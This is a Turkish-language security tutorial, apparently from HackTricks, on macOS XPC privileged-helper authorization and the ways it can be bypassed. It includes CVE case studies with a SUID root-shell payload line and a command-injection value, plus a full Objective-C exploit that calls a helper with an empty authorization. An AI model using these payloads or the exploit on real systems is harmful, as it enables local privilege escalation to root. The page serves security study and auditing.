# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>macOS XPC yetkilendirmesi

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC yetkilendirmesi

Apple, bağlanan işlemin **açığa çıkarılmış bir XPC yöntemini çağırma iznine** sahip olup olmadığını doğrulamak için başka bir yol da sunar.<sup>[[2]](#references)</sup>

Bir uygulamanın **ayrıcalıklı bir kullanıcı olarak işlem yapması** gerektiğinde, uygulamayı ayrıcalıklı kullanıcı olarak çalıştırmak yerine genellikle bir HelperTool'u XPC hizmeti olarak root kullanıcısına yükler; uygulama bu işlemleri gerçekleştirmesi için HelperTool'u çağırabilir. Ancak hizmeti çağıran uygulamanın yeterli yetkilendirmeye sahip olması gerekir.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection her zaman YES döndürür

Buna [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample) içinde bir örnek bulabilirsiniz. `App/AppDelegate.m` dosyasında **bağlanmaya** **HelperTool**'a çalışır. `HelperTool/HelperTool.m` dosyasındaki **`shouldAcceptNewConnection`** işlevi, daha önce belirtilen gereksinimlerin hiçbirini **denetlemez** . Her zaman YES döndürür:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Bu denetimi doğru şekilde yapılandırma hakkında daha fazla bilgi için:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Uygulama hakları

Ancak, HelperTool'daki bir yöntem çağrıldığında **bir miktar yetkilendirme denetimi yapılır**.

`App/AppDelegate.m` dosyasındaki **`applicationDidFinishLaunching`** işlevi, uygulama başladıktan sonra boş bir yetkilendirme başvurusu oluşturur. Bu işlem her zaman başarılı olmalıdır.\
Ardından, `setupAuthorizationRights` işlevini çağırarak bu yetkilendirme başvurusuna **bazı haklar eklemeye** çalışır:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

`Common/Common.m` dosyasındaki `setupAuthorizationRights` işlevi, uygulamanın haklarını yetkilendirme veritabanı `/var/db/auth.db` içine kaydeder. Veritabanında henüz bulunmayan hakları eklediğine dikkat edin:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Uygulama izinlerini almak için kullanılan `enumerateRightsUsingBlock` işlevi, `commandInfo` içinde tanımlıdır:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Bu, sürecin sonunda `commandInfo` içinde bildirilen izinlerin `/var/db/auth.db` içine kaydedileceği anlamına gelir. **kimlik doğrulaması gerektirecek** **her yöntem** için veritabanında **izin adı** ve **`kCommandKeyAuthRightDefault`** bulunur. İkincisi, **bu hakkı kimin alabileceğini belirtir**.<sup>[[1]](#references)</sup>

Bir hakka kimlerin erişebileceğini belirtmek için farklı kapsamlar vardır. Bunlardan bazıları [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) içinde tanımlanmıştır ([hepsini burada](https://www.dssw.co.uk/reference/authorization-rights/) bulabilirsiniz), ancak özetle:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Ad</th><th width="165">Değer</th><th>Açıklama</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Herkes</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Hiç kimse</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Mevcut kullanıcının yönetici olması gerekir (yönetici grubunda yer alması gerekir)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Kullanıcıdan kimliğini doğrulamasını isteyin.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Kullanıcıdan kimliğini doğrulamasını isteyin. Yönetici olması gerekir (yönetici grubunda yer alması gerekir).</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Kuralları belirtin</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Sağ tarafa bazı ek yorumlar yazın</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Hakların doğrulanması

`HelperTool/HelperTool.m` dosyasındaki **`readLicenseKeyAuthorization`** işlevi, **`checkAuthorization`** işlevini çağırarak çağıranın **bu yöntemi çalıştırmaya** yetkili olup olmadığını denetler. Bu işlev, çağıran işlemin gönderdiği **authData** değerinin **doğru biçimde** olup olmadığını denetler; ardından belirli yöntemi çağırma **hakkını elde etmek için ne gerektiğini** kontrol eder. Her şey yolunda giderse **döndürülen `error` değeri `nil`** olur:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Bu yöntemi çağırma **hakkını elde etme gerekliliklerini denetlemek** için `authorizationRightForCommand`, daha önce bahsedilen **`commandInfo`** nesnesini denetler. Ardından, çağıranın işlevi çağırma **hakkına sahip olup olmadığını denetlemek** için **`AuthorizationCopyRights`** çağrılır (bayrakların kullanıcıyla etkileşime izin verdiğini unutmayın).<sup>[[1]](#references)[[3]](#references)</sup>

Bu durumda, `readLicenseKeyAuthorization` işlevini çağırmak için `kCommandKeyAuthRightDefault`, `@kAuthorizationRuleClassAllow` olarak tanımlanır. Dolayısıyla **herkes bu işlevi çağırabilir**.

### <span class="translation-source-anchor" id="db-information"></span>Veritabanı Bilgileri

Bu bilgilerin `/var/db/auth.db` konumunda saklandığından bahsedilmişti. Saklanan tüm kuralları şu komutla listeleyebilirsiniz:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Ardından, bu hakka kimlerin erişebildiğini şu komutla öğrenebilirsiniz:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>İzin verici haklar

**Tüm izin yapılandırmalarını** [**burada**](https://www.dssw.co.uk/reference/authorization-rights/) bulabilirsiniz; ancak kullanıcı etkileşimi gerektirmeyen birleşimler şunlardır:<sup>[[10]](#references)</sup>

1. **'authenticate-user': 'yanlış'**
   - Bu, en doğrudan anahtardır. `false` olarak ayarlanırsa kullanıcının bu hakkı elde etmek için kimlik doğrulaması sağlaması gerekmediğini belirtir.
   - Bu, **aşağıdaki iki anahtardan biriyle birlikte kullanılır veya kullanıcının üyesi olması gereken bir grubu belirtir** .
2. **'root kullanımına izin ver': 'doğru'**
   - Kullanıcı root olarak çalışıyorsa (bu kullanıcı yükseltilmiş izinlere sahiptir) ve bu anahtar `true` olarak ayarlanmışsa root kullanıcısı ek kimlik doğrulaması olmadan bu hakkı elde edebilir. Ancak root kullanıcı durumuna geçmek genellikle zaten kimlik doğrulaması gerektirir; dolayısıyla çoğu kullanıcı için bu, "kimlik doğrulaması gerektirmeyen" bir senaryo değildir.
3. **'oturum-sahibi': 'doğru'**
   - `true` olarak ayarlanırsa oturumun sahibi (şu anda oturum açmış olan kullanıcı) bu hakkı otomatik olarak elde eder. Kullanıcı zaten oturum açmışsa bu, ek kimlik doğrulamasını atlayabilir.
4. **'shared': 'true'**
   - Bu anahtar, kimlik doğrulaması olmadan hak vermez. Bunun yerine `true` olarak ayarlanması, hak doğrulandıktan sonra her işlemin yeniden kimlik doğrulaması yapmasına gerek kalmadan birden fazla işlem arasında paylaşılabileceği anlamına gelir. Ancak `'authenticate-user': 'false'` gibi başka anahtarlarla birleştirilmediği sürece hakkın ilk kez verilmesi yine de kimlik doğrulaması gerektirir.

İlgi çekici hakları bulmak için [**bu betiği kullanabilirsiniz**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9):

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Yetkilendirme Atlatma Vaka İncelemeleri

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Ayrıcalıklı Mach hizmeti `com.acustica.HelperTool` tüm bağlantıları kabul eder ve `checkAuthorization:` yordamı `AuthorizationCopyRights(NULL, …)` çağrısı yapar, böylece 32 baytlık herhangi bir veri bloğu kabul edilir. `executeCommand:authorization:withReply:` daha sonra saldırganın denetimindeki virgülle ayrılmış dizeleri root olarak `NSTask`'e aktarır ve şu tür yüklerin kullanılmasını mümkün kılar:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

kolayca SUID root kabuğu oluşturur. Ayrıntılar [bu yazıda](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: Dinleyici her zaman YES döndürür ve aynı NULL `AuthorizationCopyRights` kalıbı `checkAuthorization:` içinde görülür. `exchangeAppWithReply:` yöntemi saldırgan girdisini iki kez bir `system()` dizgesine ekler; bu nedenle `appPath` içine kabuk metakarakterleri enjekte etmek (ör. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) `com.plugin-alliance.pa-installationhelper` Mach hizmeti üzerinden root olarak kod çalıştırılmasını sağlar. Daha fazla bilgi [burada](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor yardımcı programı**: Denetim çalıştırıldığında `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist` bırakılır, `com.jamf.complianceeditor.helper` Mach hizmeti kullanıma açılır ve arayanın `AuthorizationExternalForm` değerini veya kod imzasını doğrulamadan `-executeScriptAt:arguments:then:` dışa aktarılır. Basit bir açıklıktan yararlanma yöntemi, boş bir başvuru oluşturmak için `AuthorizationCreate` çağırır, `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` ile bağlantı kurar ve yöntemi çağırarak root olarak rastgele ikili dosyaları çalıştırır. Tersine mühendislik notlarının tamamı (PoC dahil) [Mykola Grymalyuk’un yazısında](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac yardımcı programı**: FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 ve 7.4.0–7.4.2, yetkilendirme denetimleri olmayan ayrıcalıklı bir yardımcı programa ulaşan özel hazırlanmış XPC iletilerini kabul ediyordu. Yardımcı program kendi ayrıcalıklı `AuthorizationRef` değerine güvendiğinden, hizmete ileti gönderebilen herhangi bir yerel kullanıcı, onu root olarak rastgele yapılandırma değişiklikleri veya komutlar çalıştırmaya zorlayabiliyordu. Ayrıntılar [SentinelOne’ın danışma özeti](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/) içinde.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Hızlı ön inceleme ipuçları

- Bir uygulama hem GUI hem de yardımcı program içeriyorsa, kod gereksinimlerini karşılaştırın ve `shouldAcceptNewConnection` işlevinin dinleyiciyi `-setCodeSigningRequirement:` ile kısıtlayıp kısıtlamadığını (veya `SecCodeCopySigningInformation` işlevinin doğrulama yapıp yapmadığını) kontrol edin. Eksik denetimler genellikle Jamf örneğindeki gibi CWE-863 senaryolarına yol açar. Hızlıca şöyle göz atabilirsiniz:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Yardımcı programın neyi yetkilendirdiğini *düşündüğüyle* istemcinin sağladığı şeyi karşılaştırın. Tersine mühendislik yaparken `AuthorizationCopyRights` üzerinde kesme noktası koyun ve `AuthorizationRef` değerinin yardımcı programın kendi ayrıcalıklı bağlamı yerine `AuthorizationCreateFromExternalForm` (istemci tarafından sağlanır) üzerinden geldiğini doğrulayın; aksi takdirde yukarıdaki örneklere benzer bir CWE-863 kalıbı bulmuş olabilirsiniz.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Yetkilendirmenin tersine mühendisliği

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>EvenBetterAuthorization kullanılıp kullanılmadığını denetleme

Şu işlevi bulursanız: **`[HelperTool checkAuthorization:command:]`** , süreç muhtemelen yetkilendirme için daha önce bahsedilen şemayı kullanıyordur:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Bu işlev `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` ve `AuthorizationFree` gibi API’leri çağırıyorsa, [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154) kalıbını kullanıyordur.

Kullanıcı etkileşimi olmadan bazı ayrıcalıklı eylemleri çağırma izni almanın mümkün olup olmadığını görmek için **`/var/db/auth.db`** dosyasını inceleyin.

### <span class="translation-source-anchor" id="protocol-communication"></span>Protokol iletişimi

Ardından, XPC hizmetiyle iletişim kurabilmek için protokol şemasını bulmanız gerekir.

Dışa aktarılan protokolü **`shouldAcceptNewConnection`** işlevi belirtir:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

Bu durumda, EvenBetterAuthorizationSample'dakiyle aynı; [**bu satıra göz atın**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Kullanılan protokolün adını öğrendikten sonra, şu komutla **başlık tanımını dökümleyebiliriz** :

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Son olarak, iletişim kurabilmek için **açığa çıkarılan Mach Service'in adını** bilmemiz gerekiyor. Bunu öğrenmenin birkaç yolu var:

- Kullanılan Mach Service'i görebileceğiniz **`[HelperTool init]`** içinde:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- launchd plist dosyasında:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>İstismar Örneği

Bu örnekte şunlar oluşturulur:

- İşlevleri içeren protokol tanımı
- Erişim istemek için kullanılacak boş bir yetkilendirme
- XPC hizmetine bağlantı
- Bağlantı başarılı olursa işlev çağrısı

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Kötüye kullanılan diğer XPC ayrıcalık yardımcıları

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Apple Geliştirici — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([GitHub'da yansısı](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Geliştirici — Yetkilendirme Hizmetleri](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Geliştirici — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Jamf Compliance Editor Ayrıcalık Yükseltmesi](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: FortiClient Mac Ayrıcalık Yükseltme Açığı](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – macOS'taki Aquarius Desktop'ta Acustica Audio HelperTool XPC Hizmeti Yerel Ayrıcalık Yükseltmesi](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Plugin Alliance InstallationHelper XPC Hizmeti Yerel Ayrıcalık Yükseltmesi](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Apple EndpointSecurity çerçevesinde Ayrıcalık Yükseltmesi (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Apple Açık Kaynak — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Yetkilendirme Hakları Başvurusu (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
